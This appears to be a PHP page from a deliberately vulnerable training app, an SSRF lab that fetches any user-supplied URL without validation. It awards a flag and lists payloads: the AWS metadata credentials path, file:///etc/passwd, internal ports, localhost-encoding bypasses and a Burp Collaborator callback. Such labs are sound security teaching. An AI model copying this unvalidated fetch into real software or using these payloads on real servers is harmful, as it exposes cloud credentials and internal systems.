<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'SSRF Basic';
include '../includes/header.php';
$response=''; $url='';
if(isset($_GET['url'])){
    $url=$_GET['url'];
    // VULNERABLE SSRF - fetches any URL
    $ctx=stream_context_create(['http'=>['timeout'=>5,'ignore_errors'=>true]]);
    $response=@file_get_contents($url,false,$ctx);
    if($response===false) $response="Connection failed or timeout (but request was made!)";
    siem_log($conn,'CRITICAL','SSRF_BASIC',"SSRF attempt: $url",$url);
}
?>
<div class="container">
<div class="page-title">🌐 SSRF — Server-Side Request Forgery</div>
<div class="page-desc">ID: ssrf-01 | CRITICAL — Server fetches any URL you provide</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">🔗 URL Fetcher Tool</div>
  <form method="GET">
    <div class="form-group"><label>URL to Fetch</label><input type="text" name="url" value="<?php echo htmlspecialchars($url); ?>" placeholder="http://example.com"></div>
    <button type="submit" class="btn btn-danger">🌐 Fetch URL</button>
  </form>
  <div style="margin-top:8px;display:flex;gap:6px;flex-wrap:wrap;">
    <a href="?url=http://127.0.0.1/" class="btn btn-ghost btn-sm">localhost</a>
    <a href="?url=http://127.0.0.1/vulnapp/admin/" class="btn btn-ghost btn-sm">Internal Admin</a>
    <a href="?url=http://169.254.169.254/latest/meta-data/" class="btn btn-ghost btn-sm">AWS Metadata</a>
    <a href="?url=file:///etc/passwd" class="btn btn-ghost btn-sm">file:// LFI</a>
    <a href="?url=dict://localhost:3306/" class="btn btn-ghost btn-sm">MySQL Port</a>
  </div>
  <?php if($response): ?><div class="terminal" style="margin-top:10px;"><?php echo htmlspecialchars(substr($response,0,2000)); ?></div><?php endif; ?>
  <?php if($url && (str_contains($url,'127.0.0.1')||str_contains($url,'localhost'))): ?>
  <div class="flag-box">🎉 FLAG: You performed SSRF to internal resource!</div>
  <?php endif; ?>
</div>
<div class="card">
  <div class="card-title">💡 SSRF Payloads</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ Payloads</div>
  Internal: <code>http://127.0.0.1/</code><br>
  AWS Meta: <code>http://169.254.169.254/latest/meta-data/iam/security-credentials/</code><br>
  Internal ports: <code>http://127.0.0.1:3306/</code> (MySQL)<br>
  <code>http://127.0.0.1:22/</code> (SSH banner)<br>
  File read: <code>file:///etc/passwd</code><br>
  IPv6: <code>http://[::1]/</code><br>
  Decimal: <code>http://2130706433/</code> (=127.0.0.1)
  </div>
  <div class="hint-box hint-tip" style="margin-top:8px;"><div class="hint-title">🔧 Burp Collaborator</div>
  Use Burp Collaborator URL to detect blind SSRF:<br>
  <code>http://YOUR.burpcollaborator.net</code>
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
